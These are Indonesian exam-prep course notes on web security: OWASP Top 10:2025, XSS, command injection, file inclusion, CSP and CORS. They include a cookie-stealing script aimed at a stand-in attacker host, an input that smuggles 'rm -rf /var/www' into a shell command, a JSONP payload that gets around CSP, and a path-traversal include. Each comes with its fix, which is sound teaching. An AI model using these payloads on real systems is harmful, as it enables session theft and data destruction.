---
title: Keamanan dan Privasi Aplikasi Web
mode: pola-ujian
---

## Gambaran besar

Aplikasi web menyimpan dan mengolah data milik banyak orang, sehingga setiap baris kode yang menerima input dari luar dapat menjadi pintu masuk bagi penyerang. Materi ini menjawab dua pertanyaan yang saling berkaitan. Pertanyaan pertama adalah bagaimana penyerang mencuri atau merusak data melalui aplikasi web, dan bagaimana setiap serangan itu diperbaiki. Pertanyaan kedua adalah bagaimana pengembang memperlakukan data pribadi pengguna secara layak, bahkan ketika tidak ada penyerang sama sekali.

Prinsip yang dipegang sepanjang materi adalah "untuk setiap serangan, ada perbaikannya". Pembahasan dimulai dari konsep dasar keamanan informasi, kemudian memakai OWASP Top 10:2025 sebagai peta risiko. Setelah itu, materi membahas serangan di sisi browser (Same-Origin Policy, XSS, CSP, CORS), serangan terhadap server dan sesi (SQL injection, session hijacking, CSRF, brute force, DoS), lapisan kontrol keamanan, lalu privasi dan UU PDP. Bagian terakhir merangkum semuanya menjadi templat untuk menjawab soal studi kasus.

Soal terkait: bagian Latihan Keamanan dan Privasi Aplikasi Web pada Peta Soal.

## Konsep Keamanan Informasi

Layanan digital kini menopang dan menjadi perantara hampir semua kegiatan di dunia nyata, mulai dari perbankan sampai administrasi akademik. Akibatnya, gangguan pada layanan digital langsung menjadi gangguan pada kehidupan nyata. Information security (keamanan informasi, disebut juga cyber security) adalah upaya melindungi tiga sifat layanan tersebut, yang disingkat CIA:

- **Confidentiality** (kerahasiaan): hanya pihak yang berhak yang boleh mengakses layanan dan data.
- **Integrity** (integritas): layanan selalu berperilaku benar, dan data tidak diubah oleh pihak yang tidak berhak.
- **Availability** (ketersediaan): klien yang berwenang selalu dapat mengakses layanan.

Ketiga sifat itu dijaga sambil tetap memastikan **privacy** dan **accountability**, dan semuanya harus bertahan di tengah adanya threat dan vulnerability. Slide kemudian merinci konsep keamanan menjadi tujuh istilah yang sering muncul bersama:

| Konsep | Arti |
| --- | --- |
| Confidentiality | Data hanya dapat dibaca oleh pihak yang berhak |
| Data / message integrity | Data atau pesan tidak berubah tanpa izin, dan perubahan dapat dideteksi |
| Availability | Layanan tetap dapat dipakai oleh pengguna sah |
| Authentication | Membuktikan bahwa pengguna memang orang yang ia akui |
| Authorization | Menentukan apa yang boleh dilakukan pengguna yang sudah terautentikasi |
| Accountability | Setiap tindakan dapat ditelusuri ke pelakunya, misalnya melalui log |
| Non-repudiation | Pelaku tidak dapat menyangkal tindakan yang sudah ia lakukan |

Tabel tersebut menunjukkan bahwa authentication, authorization, dan accountability adalah alat untuk menjaga CIA: authentication memastikan identitas, authorization membatasi akses sesuai identitas itu, dan accountability merekam siapa melakukan apa.

### Vulnerability, threat, attack, dan control

Empat istilah berikut menjadi kosakata dasar untuk setiap jawaban esai keamanan, sehingga perbedaannya perlu dipahami dengan tepat. **Vulnerability** (kerentanan) adalah kelemahan pada sistem keamanan, misalnya kolom komentar yang ditampilkan tanpa encoding. **Threat** (ancaman) adalah sekumpulan keadaan yang berpotensi menimbulkan kerugian, misalnya adanya pihak yang ingin mencuri sesi mahasiswa. Ketika seorang manusia benar-benar memanfaatkan vulnerability, ia melakukan **attack** (serangan), yang dalam soal sering disebut eksploitasi. Untuk melindungi sistem, pengembang memasang **control**, yaitu tindakan perlindungan.

Slide menggambarkan hubungan ini dengan metafora bendungan: air yang menekan dinding adalah threat, retakan pada dinding adalah vulnerability, dan jari orang yang menyumbat retakan adalah control. Attack tidak digambar secara eksplisit; menurut tafsiran penulis, attack adalah tindakan seseorang yang sengaja memanfaatkan retakan itu. Diagram berikut menunjukkan alurnya pada aplikasi web.

![Hubungan threat, attack, vulnerability, aset CIA, dan control](diagrams/keamanan-privasi-vtac.svg)

Diagram tersebut memperlihatkan bahwa threat baru menimbulkan kerugian ketika diwujudkan oleh attack, dan attack hanya berhasil bila menemukan vulnerability. Karena itu, control bekerja di dua titik: menutup vulnerability sebelum diserang (prevent, deter), atau mendeteksi dan memulihkan kerusakan pada aset setelah serangan terjadi (detect, recover).

> [!example] Contoh
> Diadaptasi dari slide. Pada sebuah LMS, vulnerability-nya adalah halaman forum yang menampilkan isi komentar apa adanya. Threat-nya adalah mahasiswa iseng yang ingin masuk ke akun dosen. Attack-nya adalah mengirim komentar berisi `<script>` yang mengirim `document.cookie` ke server penyerang. Dampaknya mengenai confidentiality, karena cookie sesi dosen bocor. Control-nya adalah output encoding, CSP, dan cookie `HttpOnly`.

> [!warning] Miskonsepsi umum
> Vulnerability dan threat sering dianggap sama. Vulnerability adalah kelemahan di dalam sistem dan tetap ada walaupun belum ada yang menyerang, sedangkan threat adalah keadaan di luar sistem yang berpotensi merugikan. Sistem tanpa vulnerability tetap memiliki threat, tetapi threat itu tidak dapat diwujudkan menjadi attack yang berhasil.

### Empat kategori threat

Slide mengelompokkan threat terhadap informasi menjadi empat kategori. Setiap kategori menyerang satu sifat CIA tertentu, sehingga pengelompokan ini membantu menentukan dampak sebuah serangan.

| Kategori | Gambaran pada slide | Yang terjadi | Sifat yang diserang |
| --- | --- | --- | --- |
| Interception | Aliran bola dibelokkan ke saluran lain | Pihak tak berhak menyadap data, misalnya sniffing cookie pada HTTP | Confidentiality |
| Interruption | Aliran bola menabrak dinding dan berhenti | Layanan terhenti atau tidak dapat dipakai, misalnya DoS | Availability |
| Modification | Bentuk kotak berubah menjadi lingkaran | Data diubah oleh pihak tak berhak, misalnya SQL injection `UPDATE` | Integrity |
| Fabrication | Palu memukul paku baru ke papan | Data atau transaksi palsu dibuat seolah-olah sah, misalnya CSRF | Integrity dan authenticity |

### Langkah pengerjaan

Resep ini dipakai setiap kali soal meminta menjelaskan sebuah kerentanan beserta eksploitasi dan solusinya, misalnya bagian (b), (c), dan (d) soal studi kasus atau bagian (c) soal OWASP.

Input soal: nama kerentanan atau fitur aplikasi yang rawan.

1. Tuliskan **vulnerability** dalam satu kalimat yang menyebut letaknya di aplikasi, misalnya "parameter `id` pada `/nilai/{id}` tidak dicek kepemilikannya".
2. Tuliskan **attack** (eksploitasi) sebagai langkah konkret penyerang, termasuk input yang ia kirim.
3. Tuliskan **dampak** dengan menyebut sifat CIA yang rusak dan data apa yang bocor atau berubah.
4. Tuliskan **control** utama (prevent) dan satu control pendukung (detect atau limit damage), masing-masing dengan cara kerjanya.
5. Bila soal menyebut OWASP, tambahkan kode risikonya, misalnya A01 Broken Access Control.

Bentuk jawaban akhir: satu paragraf atau satu baris tabel per kerentanan dengan urutan vulnerability, eksploitasi, dampak, solusi.

## Software Security dan OWASP Top 10

Banyak orang menyamakan keamanan aplikasi web dengan keamanan jaringan, padahal keduanya melindungi lapisan yang berbeda. Software security adalah upaya mengamankan custom code yang menjalankan aplikasi web, library yang dipakainya, sistem backend, serta web server dan application server. Sebaliknya, network security mengamankan lalu lintas jaringan dengan firewall, SSL, intrusion detection system, serta hardening sistem operasi dan database. Perbedaan pentingnya adalah network security hampir tidak memeriksa isi lalu lintas HTTP.

### Kode adalah bagian dari perimeter keamanan

Slide menggambarkan dua lapisan. Di lapisan jaringan terdapat firewall, web server, application server, dan sistem operasi yang sudah di-hardening. Di lapisan aplikasi terdapat kode buatan sendiri yang terhubung ke database, sistem lama, web service, direktori, data SDM, dan billing. Serangan aplikasi berupa request HTTP yang sah secara format, sehingga ia lolos melewati firewall, diteruskan oleh server ke kode aplikasi, lalu oleh kode aplikasi diteruskan lagi ke database. Akibatnya, perimeter keamanan memiliki lubang besar di lapisan aplikasi, dan perlindungan lapisan jaringan (firewall, SSL, IDS, hardening) tidak dapat menghentikan atau mendeteksi serangan di lapisan aplikasi.

Slide memberi tiga alasan mengapa keamanan aplikasi menjadi tanggung jawab pengembang. Pertama, serangan aplikasi web sangat sering terjadi, mudah dilakukan tanpa alat khusus, dan kecil kemungkinannya terdeteksi. Kedua, dari ratusan ribu pengembang, hanya sebagian kecil yang mendapat pelatihan keamanan. Ketiga, dampaknya berat: isi database bocor atau rusak, penyerang mendapat akses root ke server, autentikasi dan kontrol akses hilang, serta situs dirusak (defacement) atau dipakai untuk menyerang pihak lain. Kesimpulannya, keamanan aplikasi sama pentingnya dengan keamanan jaringan.

> [!warning] Miskonsepsi umum
> Firewall, NIDS, atau penempatan server di DMZ sering dianggap sebagai tindakan web application security. Ketiganya adalah kontrol lapisan jaringan. Serangan seperti SQL injection atau XSS berjalan di dalam request HTTP yang tampak normal, sehingga hanya perbaikan pada kode aplikasi (misalnya prepared statement atau CSRF token) yang menutupnya.

### OWASP Top 10:2025 sebagai peta risiko

OWASP (Open Worldwide Application Security Project) adalah komunitas terbuka yang menyusun daftar gratis berisi risiko paling kritis pada aplikasi web. Edisi 2025 diumumkan pada November 2025 dan difinalkan pada Januari 2026. Kuliah memakai daftar ini sebagai peta: setiap risiko dihubungkan ke bagian materi yang membahas serangan dan perbaikannya.

| Kode | Risiko | Dibahas pada |
| --- | --- | --- |
| A01 | Broken Access Control | Authorization dan access control |
| A02 | Security Misconfiguration | CORS dan security header |
| A03 | Software Supply Chain Failures | Software supply chain |
| A04 | Cryptographic Failures | HTTPS, hashing password, enkripsi |
| A05 | Injection | XSS dan SQL injection |
| A06 | Insecure Design | CSRF dan trade-off lockout |
| A07 | Authentication Failures | Session, brute force, MFA |
| A08 | Software or Data Integrity Failures | Subresource Integrity |
| A09 | Security Logging and Alerting Failures | Logging dan monitoring |
| A10 | Mishandling of Exceptional Conditions | Tidak dibahas di kuliah ini |

Kuliah membahas A02 dan A05 paling dalam. Untuk soal ujian, daftar ini paling sering ditanyakan dalam bentuk "kerentanan OWASP yang dapat dimanfaatkan untuk mencuri data pengguna". Diagram berikut memasangkan setiap risiko dengan contoh serangan pencuri data yang dibahas di materi ini.

![Peta OWASP Top 10:2025 ke contoh serangan yang mencuri data pengguna](diagrams/keamanan-privasi-owasp.svg)

Peta tersebut menunjukkan bahwa empat risiko paling langsung terkait pencurian data adalah A01 (penyerang membaca data milik orang lain), A04 (data terbaca karena tidak dienkripsi atau hash-nya lemah), A05 (penyerang menyuntikkan kode yang membaca data), dan A07 (penyerang mengambil alih akun atau sesi). Risiko lain tetap dapat dipakai sebagai jawaban, tetapi jalur pencuriannya tidak langsung, misalnya A02 baru membocorkan data bila konfigurasi CORS terlalu longgar.

### Langkah pengerjaan

#### Kerentanan OWASP Top 10 untuk mencuri data pengguna

Input soal: jumlah kerentanan yang diminta (biasanya empat).

1. Pilih empat risiko inti: A01 Broken Access Control, A04 Cryptographic Failures, A05 Injection, dan A07 Authentication Failures. Bila diminta lebih dari empat, tambahkan A02 Security Misconfiguration dan A06 Insecure Design.
2. Untuk setiap risiko, tulis nama resminya, satu kalimat arti, lalu satu contoh serangan konkret yang mencuri data (IDOR, sniffing atau hash lemah, XSS atau SQL injection, session hijacking atau brute force).
3. Tutup setiap butir dengan satu perbaikan singkat, karena penguji menghargai jawaban yang menunjukkan pemahaman sebab dan solusi.

Bentuk jawaban akhir: daftar bernomor "kode dan nama risiko: arti, contoh pencurian data, perbaikan".

#### Pilihan ganda tindakan web application security

Input soal: daftar tindakan, sebagian di lapisan jaringan dan sebagian di lapisan aplikasi.

1. Tandai tindakan lapisan jaringan sebagai salah: firewall, NIDS, inspeksi routing table, penempatan server di DMZ.
2. Tandai tindakan yang mengubah perilaku kode aplikasi sebagai benar: CSRF token, prepared statement, output encoding, pemeriksaan otorisasi di server, cookie `HttpOnly`.
3. Bila soal berbunyi "tindakan pada web application security" secara umum, tetap gunakan batas lapisan tersebut, karena slide menyatakan bahwa perlindungan jaringan tidak menghentikan serangan aplikasi.

Bentuk jawaban akhir: setiap opsi dinyatakan benar atau salah dengan alasan lapisannya.

## Same-Origin Policy, Cookie, dan Session

Serangan di sisi browser hanya dapat dipahami setelah aturan dasar browser dipahami, yaitu Same-Origin Policy (SOP). SOP adalah aturan browser yang membatasi interaksi antar-origin. Sebuah **origin** terdiri atas tiga bagian: scheme (misalnya `https://`), host (misalnya `app.com`), dan port (misalnya `:443`). Dua URL disebut same origin hanya bila ketiga bagian itu sama, sedangkan path tidak ikut dihitung.

| Dibandingkan dengan `https://app.com` | Same origin? | Alasan |
| --- | --- | --- |
| `https://app.com/profile` | Ya | Path tidak dihitung |
| `http://app.com` | Tidak | Scheme berbeda |
| `https://api.app.com` | Tidak | Host berbeda |
| `https://app.com:8443` | Tidak | Port berbeda |

SOP memblokir pembacaan respons, DOM, atau cookie milik origin lain. Misalnya, halaman di `evil.com` tidak dapat memanggil `fetch()` ke `/api/profile` milik situs Anda lalu membaca hasilnya. Namun, SOP tetap mengizinkan dua hal: menyematkan `<script>`, `<img>`, atau `<iframe>` dari origin lain, dan mengirim form ke origin lain. Celah kedua inilah yang dimanfaatkan CSRF. Selain itu, SOP tidak berdaya bila script penyerang berhasil berjalan di dalam origin Anda sendiri, dan keadaan itulah yang disebut XSS.

### Cookie sebagai kunci sesi

HTTP bersifat stateless, sehingga server mengingat pengguna yang sudah login melalui session cookie. Urutannya pada slide adalah sebagai berikut:

1. Browser mengirim `POST /login` berisi username dan password.
2. Server menjawab dengan `Set-Cookie: sid=9f2c41…; HttpOnly`.
3. Browser mengirim `GET /profile` dengan header `Cookie: sid=9f2c41…`.
4. Browser mengirim `POST /transfer` dengan header `Cookie: sid=9f2c41…`.

Pada langkah 3 dan 4, browser menambahkan cookie dengan sendirinya tanpa campur tangan halaman. Karena cookie menggantikan password setelah login, cookie menjadi kunci yang diincar penyerang melalui tiga jalur berikut:

- **XSS mencurinya**: script yang disuntikkan membaca `document.cookie`, kecuali cookie diberi atribut `HttpOnly`.
- **Session hijacking memakainya ulang**: siapa pun yang memegang session ID dianggap sebagai pemiliknya sampai sesi berakhir.
- **CSRF menumpanginya**: browser melampirkan cookie pada request yang dipalsukan oleh situs lain.

Ketiga jalur ini dibahas satu per satu pada bagian berikutnya, dimulai dari XSS.

## Injection dan Cross-Site Scripting

Injection adalah kelas serangan ketika input yang tidak tepercaya diperlakukan sebagai kode atau perintah, lalu dieksekusi. Hasilnya dapat berupa data yang bocor atau berubah, akun yang dibajak, atau server yang dikuasai. Kuliah membahas dua bentuk: di browser berupa cross-site scripting (XSS), dan di server berupa SQL injection. Bentuk lain yang disebut slide adalah OS command injection dan buffer overflow. Dalam OWASP Top 10:2025, semuanya termasuk A05 Injection.

### Cross-site scripting

Cross-site scripting (XSS) terjadi ketika penyerang berhasil memasukkan JavaScript miliknya ke halaman yang dikirim server Anda kepada pengguna lain. Script itu berjalan di origin situs Anda, sehingga SOP tidak menghentikannya: script dapat membaca halaman, memanggil API Anda atas nama korban, dan mencuri cookie. Slide membedakan tiga jenis XSS:

- **Reflected XSS**: payload ada di request (misalnya parameter URL) dan dipantulkan kembali di respons.
- **Stored XSS**: payload disimpan di server (misalnya komentar atau profil) dan disajikan kepada setiap pengunjung.
- **DOM-based XSS**: JavaScript di sisi klien menulis data tak tepercaya ke halaman, misalnya melalui `innerHTML`.

![Alur stored XSS dan reflected XSS beserta pemutusnya](diagrams/keamanan-privasi-xss.svg)

Diagram tersebut menunjukkan perbedaan utama kedua jenis. Pada stored XSS, penyerang cukup sekali mengirim payload dan semua pengunjung halaman terkena. Pada reflected XSS, payload tidak disimpan, sehingga hanya korban yang mengeklik tautan buatan penyerang yang terkena. Pada keduanya, titik kegagalannya sama, yaitu server menampilkan input tanpa encoding, sehingga perbaikannya pun sama.

Slide mencontohkan reflected XSS pada fitur pencarian. Request normal `http://www.domain.com/query?question=cookies` menghasilkan respons berikut.

```html
<p>Your query for 'cookies' returned the following results:</p>
```

Penyerang lalu mengganti parameter menjadi `question=cookies+%3Cscript%3Emalicious-script%3C/script%3E`. Server memantulkan parameter tanpa encoding, sehingga respons memuat tag script yang dijalankan browser. Script berbahaya pada slide mencuri cookie dengan membuat permintaan gambar ke server penyerang:

```html
<script>
  i = new Image();
  i.src = "http://www.hackerhome.org/log_cookie?cookie=" + escape(document.cookie);
</script>
```

### Memperbaiki XSS

Validasi input membantu, tetapi slide menegaskan bahwa perbaikan utama XSS adalah **output encoding**, yaitu mengubah karakter khusus seperti `<` dan `"` menjadi entitas HTML ketika data ditampilkan. Slide memberi empat langkah perbaikan:

1. **Encode sesuai konteks.** Body HTML, atribut, JavaScript, dan URL masing-masing membutuhkan aturan escaping sendiri.
2. **Biarkan framework melakukan escaping.** React, Vue, Blade, dan EJS `<%= %>` melakukan escaping secara default, sehingga hindari `innerHTML`, `dangerouslySetInnerHTML`, dan `v-html`.
3. **Sanitasi HTML kaya.** Bila pengguna memang boleh mengirim HTML, bersihkan dengan library seperti DOMPurify.
4. **Batasi dampak.** Cookie `HttpOnly` tidak dapat dibaca oleh script yang disuntikkan.

Kode berikut menunjukkan pasangan versi rentan dan versi aman di sisi DOM dan di template server.

```js
// rentan: innerHTML mem-parse HTML, sehingga <img onerror=...> berjalan
el.innerHTML = "Hello " + name;
// aman: data diperlakukan sebagai teks biasa
el.textContent = "Hello " + name;
```

```php
<!-- rentan: keluaran mentah -->
<p><?= $_GET['q'] ?></p>
<!-- aman: di-encode sebagai HTML -->
<p><?= htmlspecialchars($_GET['q'], ENT_QUOTES) ?></p>
```

Satu titik yang terlewat sudah cukup bagi penyerang. Oleh karena itu, slide menambahkan lapis kedua, yaitu Content Security Policy, yang dibahas pada bagian berikutnya.

> [!warning] Miskonsepsi umum
> Banyak yang mengira XSS diperbaiki dengan memvalidasi input saja. Validasi input menolak sebagian payload, tetapi data yang sah pun dapat berbahaya di konteks tertentu, misalnya nama dengan tanda petik di dalam atribut HTML. Perbaikan yang benar adalah encoding pada saat output sesuai konteksnya.

### Injection perintah sistem dan file inclusion

Prinsip injection berlaku untuk setiap interpreter, bukan hanya browser dan database. **OS command injection** terjadi ketika input digabungkan ke perintah shell, misalnya `exec('mkdir /tmp/' . $uid)`. Bila penyerang mengirim `uid` berisi `x; rm -rf /var/www`, shell menjalankan dua perintah karena tanda `;` memisahkan perintah. **File inclusion** terjadi ketika input menentukan file yang dimuat oleh interpreter, misalnya `include($_REQUEST['file'] . '.php')`. Penyerang dapat mengirim path seperti `../../config` untuk memuat file lain di server (local file inclusion), atau URL ke server miliknya bila konfigurasi PHP mengizinkan include jarak jauh (remote file inclusion), sehingga kode penyerang ikut dieksekusi.

Perbaikan keduanya mengikuti pola yang sama dengan SQL injection: jangan biarkan input menjadi bagian dari perintah. Untuk file inclusion, pilih file dari allowlist tetap. Untuk perintah sistem, pakai fungsi bawaan bahasa (misalnya `mkdir()` di PHP) alih-alih shell, validasi input dengan pola ketat, dan bila shell tetap diperlukan, escape argumennya dengan `escapeshellarg()`.

### Langkah pengerjaan

#### Tinjauan kode: masalah keamanan, letak, dan perbaikan

Input soal: potongan kode bernomor baris, biasanya PHP.

1. Tandai setiap **sumber input tak tepercaya**: `$_GET`, `$_POST`, `$_REQUEST`, `$_COOKIE`, header, dan isi file unggahan.
2. Ikuti setiap input sampai ke **sink**, yaitu fungsi yang menafsirkan teks sebagai kode atau perintah: `include`/`require` (file inclusion), `exec`/`system`/`shell_exec` (command injection), query SQL (SQL injection), `echo` ke HTML (XSS).
3. Untuk setiap pasangan sumber dan sink, periksa apakah ada perlindungan yang sesuai konteks: allowlist, validasi pola, prepared statement, `escapeshellarg`, atau `htmlspecialchars`/`htmlentities`.
4. Periksa juga **kesalahan logika** di sekitar perlindungan, misalnya `isset()` dipanggil pada variabel hasil fungsi sehingga selalu bernilai benar.
5. Tulis setiap temuan dengan format nomor baris, nama kerentanan, contoh input penyerang, dampak, dan kode perbaikan.

Bentuk jawaban akhir: tabel atau daftar per baris rentan, diikuti kode perbaikan lengkap.

#### Pilihan ganda ancaman pencuri data di browser pengguna

Input soal: daftar nama serangan.

1. Tanyakan untuk setiap opsi: apakah serangan ini membuat data korban terbaca oleh penyerang?
2. XSS membaca cookie dan DOM korban, sehingga benar. IDOR (Insecure Direct Object Reference) membuat penyerang membaca data milik pengguna lain dengan mengganti ID, sehingga benar. Client-state manipulation (mengubah data yang disimpan di sisi klien, seperti hidden field atau cookie berisi harga atau peran) dapat membuka data atau hak yang bukan milik penyerang, sehingga benar.
3. CSRF membuat korban melakukan aksi tanpa sadar, tetapi penyerang tidak dapat membaca respons karena SOP, sehingga CSRF lebih tepat disebut ancaman integritas. Nyatakan alasan ini bila memilihnya sebagai salah.

Bentuk jawaban akhir: setiap opsi dinyatakan benar atau salah dengan satu kalimat alasan.

## Content Security Policy

Output encoding memperbaiki bug di dalam kode, tetapi satu titik yang terlewat sudah cukup untuk XSS. Content Security Policy (CSP) adalah lapis pertahanan kedua: server mengirim daftar sumber script yang diizinkan, dan browser menolak setiap script yang tidak ada di daftar tersebut. Slide mengibaratkan output encoding sebagai "mengunci pintu", sedangkan CSP sebagai "penjaga dengan daftar tamu". Dengan header `Content-Security-Policy: script-src 'self'`, script milik situs sendiri tetap berjalan, sedangkan `<script>` yang disuntikkan ditolak. Perlu diingat bahwa CSP tidak memperbaiki bug, melainkan mencegah kode yang disuntikkan berjalan.

### Cara mengirim CSP

CSP dikirim dengan dua cara. Cara yang dianjurkan adalah header respons HTTP, misalnya `Content-Security-Policy: default-src 'self'`. Cara cadangan adalah tag meta, `<meta http-equiv="Content-Security-Policy" content="default-src 'self'">`. Tag meta memiliki keterbatasan: ia tidak dapat memakai `frame-ancestors`, `sandbox`, atau reporting, dan hanya melindungi konten yang muncul setelah tag. Bila header dan meta dipakai bersama, kedua kebijakan diberlakukan. Header dipasang di server, misalnya seperti berikut.

```js
// Express
res.setHeader('Content-Security-Policy', "default-src 'self'");
```

```php
// PHP
header("Content-Security-Policy: default-src 'self'");
```

Hasilnya dapat dilihat di DevTools, tab Network, pilih halaman, lalu Response Headers.

### Directive dan source value

CSP tersusun atas directive, yaitu aturan untuk satu jenis sumber daya. Tiga directive yang paling penting terhadap XSS adalah `script-src`, `object-src`, dan `base-uri`.

| Directive | Yang dikendalikan | Nilai umum |
| --- | --- | --- |
| `default-src` | Cadangan untuk setiap fetch directive yang tidak diatur | `'self'` |
| `script-src` | JavaScript | `'nonce-…' 'strict-dynamic'` |
| `style-src` | CSS | `'self'` |
| `img-src` | Gambar | `'self' data: https:` |
| `connect-src` | `fetch()`, XHR, WebSocket | `'self' https://api.app.com` |
| `object-src` | Plugin `<object>`, `<embed>` | `'none'` |
| `base-uri` | Tag `<base>`, yang dapat mengalihkan URL relatif | `'none'` |
| `form-action` | Tujuan pengiriman form | `'self'` |
| `frame-ancestors` | Siapa yang boleh memuat halaman dalam frame (clickjacking) | `'none'` |

Directive `frame-ancestors` menggantikan header lama `X-Frame-Options`. Nilai di dalam directive disebut source value, dan sebagian aman sedangkan sebagian berbahaya:

| Source value aman | Arti | Source value berbahaya | Akibat |
| --- | --- | --- | --- |
| `'self'` | Origin yang sama dengan halaman | `'unsafe-inline'` | Setiap inline `<script>` atau `onclick` berjalan, sehingga XSS kembali berjalan |
| `'none'` | Tidak ada yang diizinkan | `'unsafe-eval'` | `eval()` dan `new Function()` diizinkan, sehingga string menjadi kode |
| `https://cdn.example.com` | Hanya host tersebut | `*` atau `https:` | Host mana pun diizinkan, sehingga penyerang cukup menaruh script di host lain |
| `'nonce-R4nd0m'` | Script yang membawa nonce per respons ini | | |
| `'sha256-…'` | Inline script dengan hash persis ini | | |
| `'strict-dynamic'` | Script yang dimuat oleh script tepercaya ikut dipercaya | | |

### Allowlist CSP dibandingkan strict CSP

Allowlist CSP mempercayai host, misalnya `script-src 'self' https://cdn.example.com https://trusted.example.com`. Kebijakan ini mudah ditulis, tetapi juga mudah dilewati: bila host yang diizinkan menyajikan endpoint JSONP atau library lama, penyerang cukup memuat `https://trusted.example.com/jsonp?callback=alert(document.domain)//`, dan karena script itu berasal dari host yang diizinkan, CSP membiarkannya berjalan.

Strict CSP, yang dianjurkan, mempercayai script satu per satu, bukan host. Server membuat nonce acak baru untuk setiap respons dan menempelkannya pada script yang sah.

```http
Content-Security-Policy: script-src 'nonce-{RANDOM}' 'strict-dynamic'; object-src 'none'; base-uri 'none';
```

```html
<script nonce="{RANDOM}" src="/app.js"></script>
```

Penyerang tidak dapat menebak nonce, sehingga script yang disuntikkan tidak berjalan. Sementara itu, `'strict-dynamic'` mengizinkan script tepercaya memuat script lain, sehingga bundler dan widget tetap bekerja.

### Menerapkan CSP dengan aman

Mengaktifkan CSP secara langsung berisiko merusak fitur yang memakai inline script. Slide menganjurkan empat tahap:

1. **Report-Only**: kirim header `Content-Security-Policy-Report-Only`, sehingga belum ada yang diblokir.
2. **Collect**: browser melaporkan setiap pelanggaran ke endpoint Anda.
3. **Fix**: pindahkan inline script dan handler `onclick` ke file, lalu tambahkan nonce.
4. **Enforce**: ganti ke header `Content-Security-Policy` dan biarkan pelaporan tetap aktif.

```http
Content-Security-Policy-Report-Only:
  script-src 'nonce-{RANDOM}' 'strict-dynamic'; object-src 'none';
  base-uri 'none'; report-uri /csp-report; report-to csp-endpoint
Reporting-Endpoints: csp-endpoint="https://app.example.com/csp-report"
```

Laporan sebaiknya dikirim dengan `report-uri` dan `report-to` sekaligus, karena dukungan browser terhadap `report-to` belum merata.

### Batasan CSP

CSP memiliki beberapa batasan yang perlu diingat. Handler inline seperti `onclick="…"` diblokir, sehingga harus dipindahkan ke `addEventListener` di script yang ber-nonce atau script eksternal. Script pihak ketiga, seperti analytics, membutuhkan nonce Anda atau harus dimuat oleh script tepercaya di bawah `'strict-dynamic'`. Nonce harus tidak dapat ditebak dan baru di setiap respons, karena nonce yang di-cache atau dipakai ulang juga berguna bagi penyerang. CSP juga tidak menghentikan injeksi HTML non-script, misalnya form login palsu. Karena itu, CSP adalah defense in depth, bukan perbaikan utama, sehingga output encoding tetap wajib. Sebagai langkah lanjutan opsional, Trusted Types (`require-trusted-types-for 'script'`) mengunci sink DOM seperti `innerHTML` terhadap DOM-based XSS.

> [!warning] Miskonsepsi umum
> CSP sering dianggap cukup sehingga output encoding boleh diabaikan. CSP hanya menahan script yang tidak terdaftar, sehingga kebijakan dengan `'unsafe-inline'`, host terlalu longgar, atau injeksi HTML berupa form palsu tetap lolos. CSP menangkap yang terlewat, bukan menggantikan perbaikan bug.

## CORS dan Security Header

CSP mengatur apa yang boleh dimuat oleh halaman Anda, sedangkan Cross-Origin Resource Sharing (CORS) mengatur siapa yang boleh membaca respons server Anda. CORS adalah cara terkendali untuk melonggarkan SOP: server menyatakan izinnya melalui header `Access-Control-Allow-Origin`. Karena CORS melonggarkan SOP, CORS tidak pernah melindungi server. Kesalahan konfigurasi CORS termasuk A02 Security Misconfiguration dalam OWASP.

### Cara kerja CORS

Slide membedakan tiga keadaan:

1. **Same origin.** Halaman di `app.com` memanggil `app.com/api`. Tidak ada header CORS yang terlibat, dan JavaScript membaca respons.
2. **Cross-origin yang diizinkan.** Halaman di `app.com` memanggil `api.shop.com` dengan header `Origin: https://app.com`. Server menjawab dengan `Access-Control-Allow-Origin: https://app.com`, sehingga JavaScript boleh membaca respons.
3. **Cross-origin yang tidak diizinkan.** Halaman di `evil.com` memanggil `api.shop.com/orders`. Server menjawab `200 OK` tanpa `Access-Control-Allow-Origin`, sehingga browser memblokir pembacaan respons. Namun, request tetap sampai ke server.

Keadaan ketiga menunjukkan fakta terpenting: CORS ditegakkan oleh browser pada saat membaca respons. CORS tidak pernah mencegah request dikirim, sehingga server tetap wajib memeriksa autentikasi dan otorisasi.

### Preflight

Untuk request yang tidak sederhana, browser bertanya lebih dulu dengan request `OPTIONS` yang disebut preflight. Preflight terjadi untuk method `PUT`, `PATCH`, dan `DELETE`, untuk `Content-Type: application/json`, dan untuk header khusus seperti `Authorization`.

![Urutan CORS preflight sebelum request PUT lintas origin](diagrams/keamanan-privasi-cors.svg)

Diagram tersebut menunjukkan bahwa request `PUT` asli baru dikirim setelah browser menerima izin yang cocok pada preflight. Nilai `Access-Control-Max-Age: 600` berarti hasil preflight boleh di-cache selama 600 detik atau 10 menit, sehingga request berikutnya tidak perlu bertanya ulang.

| Header | Dikirim oleh | Arti |
| --- | --- | --- |
| `Origin` | Browser | Origin halaman |
| `Access-Control-Request-Method` | Browser, hanya pada preflight | Method yang ingin dipakai |
| `Access-Control-Request-Headers` | Browser, hanya pada preflight | Header tambahan yang ingin dipakai |
| `Access-Control-Allow-Origin` | Server | Siapa yang boleh membaca, atau `*` |
| `Access-Control-Allow-Methods` | Server | Method yang diizinkan |
| `Access-Control-Allow-Headers` | Server | Header request yang diizinkan |
| `Access-Control-Allow-Credentials` | Server | Cookie boleh disertakan, tidak pernah bersama `*` |
| `Access-Control-Expose-Headers` | Server | Header respons yang boleh dibaca JavaScript |
| `Access-Control-Max-Age` | Server | Lama cache preflight dalam detik |

Dua header yang paling sering salah dikonfigurasi adalah `Access-Control-Allow-Origin` dan `Access-Control-Allow-Credentials`. Jebakan terbesarnya adalah server yang memantulkan header `Origin` apa pun ke `Access-Control-Allow-Origin` sambil mengirim `Access-Control-Allow-Credentials: true`. Dengan konfigurasi itu, halaman di `evil.com` dapat memanggil API Anda dengan cookie korban dan membaca respons berisi data pribadi korban.

> [!warning] Miskonsepsi umum
> CORS sering dianggap sebagai mekanisme keamanan yang ditegakkan oleh server pemilik resource. Yang benar, CORS ditegakkan oleh browser, dan server hanya memberi izin melalui header. CORS juga bukan pertahanan terhadap CSRF, karena request palsu tetap terkirim beserta cookie; CORS hanya mencegah penyerang membaca respons.

### Security header

Selain CSP dan CORS, beberapa header respons lain menutup serangan tertentu dengan biaya yang sangat kecil.

| Header | Contoh nilai | Melindungi dari |
| --- | --- | --- |
| `Content-Security-Policy` | `script-src 'nonce-…' 'strict-dynamic'; object-src 'none'` | XSS, script yang disuntikkan |
| `Access-Control-Allow-Origin` | `https://app.example.com` | Pembacaan lintas origin yang tidak diinginkan, bila diatur sempit |
